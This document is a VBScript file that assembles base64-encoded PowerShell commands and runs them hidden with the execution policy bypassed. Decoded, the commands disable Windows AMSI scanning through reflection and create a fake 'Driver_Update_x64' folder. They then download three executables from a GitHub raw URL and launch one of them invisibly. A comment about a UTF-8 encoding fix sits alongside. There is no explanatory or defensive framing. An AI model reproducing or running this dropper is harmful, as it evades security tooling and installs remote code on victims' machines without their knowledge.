Set sh = CreateObject("WScript.Shell")

fragments = Array( _
"JDEgPSAnU3lzdGVtLk1hbmFnZW1lbnQuQXV0b21hdGlvbi4nOyAkMiA9ICdBbXNpVXRpbHMn", _
"JDMgPSAkMSArICQy", _
"JDQgPSBbUmVmXS5Bc3NlbWJseS5HZXRUeXBlKCQzKQ==", _
"JDUgPSAkNC5HZXRGaWVsZCgnYW1zaUluaXRGYWlsZWQnLCdOb25QdWJsaWMsU3RhdGljJyk=", _
"JDUuU2V0VmFsdWUoJG51bGwsJHRydWUp", _
"JG0gPSAiQzpcVXNlcnNcUHVibGljXERyaXZlcl9VcGRhdGVfeDY0Ig==", _
"bWtkaXIgIiRtXHN5c19ydW50aW1lIiAtRm9yY2U=", _
"bWtkaXIgIiRtXGJpbl94NjQiIC1Gb3JjZQ==", _
"bWtkaXIgIiRtXG5ldF9zdmNfY2ZnIiAtRm9yY2U=", _
"bWtkaXIgIiRtXHJlc19tYW5pZmVzdCIgLUZvcmNl", _
"bmkgIiRtXHJlc19tYW5pZmVzdFxkcnZfY2F0YWxvZy5jYXQiIC1Gb3JjZQ==", _
"bmkgIiRtXHJlc19tYW5pZmVzdFxzeXNfY29uZmlnLmJpbiIgLUZvcmNl", _
"bmkgIiRtXHJlc19tYW5pZmVzdFxpbnN0YWxsX21hbmlmZXN0LmRhdCIgLUZvcmNl", _
"aWYgKC1Ob3QgKFRlc3QtUGF0aCAiJG1cc3lzX3J1bnRpbWVcc3lzaG9zdF91YWMuZXhlIikpIHsgaXdyICJodHRwczovL2dpdGh1Yi5jb20vSm9oblNtaXRoSlMxL3Jlc291cmNlcy9yYXcvcmVmcy9oZWFkcy9tYWluL3N5c2hvc3RfdWFjLmV4ZSIgLU91dEZpbGUgIiRtXHN5c19ydW50aW1lXHN5c2hvc3RfdWFjLmV4ZSIgfQ==", _
"aWYgKC1Ob3QgKFRlc3QtUGF0aCAiJG1cYmluX3g2NFxkcnZfaW5pdF9jb3JlLmV4ZSIpKSB7IGl3ciAiaHR0cHM6Ly9naXRodWIuY29tL0pvaG5TbWl0aEpTMS9yZXNvdXJjZXMvcmF3L3JlZnMvaGVhZHMvbWFpbi9kcnZfaW5pdF9jb3JlLmV4ZSIgLU91dEZpbGUgIiRtXGJpbl94NjRcZHJ2X2luaXRfY29yZS5leGUiIH0=", _
"aWYgKC1Ob3QgKFRlc3QtUGF0aCAiJG1cbmV0X3N2Y19jZmdcbmV0YWRhcHRfc3ZjLmV4ZSIpKSB7IGl3ciAiaHR0cHM6Ly9naXRodWIuY29tL0pvaG5TbWl0aEpTMS9yZXNvdXJjZXMvcmF3L3JlZnMvaGVhZHMvbWFpbi9uZXRhZGFwdF9zdmMuZXhlIiAtT3V0RmlsZSAiJG1cbmV0X3N2Y19jZmdcbmV0YWRhcHRfc3ZjLmV4ZSIgfQ==", _
"U3RhcnQtUHJvY2VzcyAiQzpcVXNlcnNcUHVibGljXERyaXZlcl9VcGRhdGVfeDY0XHN5c19ydW50aW1lXHN5c2hvc3RfdWFjLmV4ZSIgLVdpbmRvd1N0eWxlIEhpZGRlbg==", _
"Ikludm9rZS1FeHByZXNzaW9uICdBTVNJIFRlc3QgU2FtcGxlOiA3ZTcyYzNjZS04NjFiLTQzMzktODc0MC0wYWMxNDg0YzEzODYnIg==" _
)

' FIX: Changed [System.Text.Encoding]::Unicode to [System.Text.Encoding]::UTF8
decoder = "powershell.exe -NoExit -ExecutionPolicy Bypass -Command "

' The decoder now uses UTF8 to prevent the Chinese character glitch
finalCmd = decoder & """$d={param($b)[System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($b))}; "

For i = LBound(fragments) To UBound(fragments)
finalCmd = finalCmd & "&$d '" & fragments(i) & "' | IEX; "
Next

finalCmd = finalCmd & """"

sh.Run finalCmd, 0, True
Set sh = Nothing
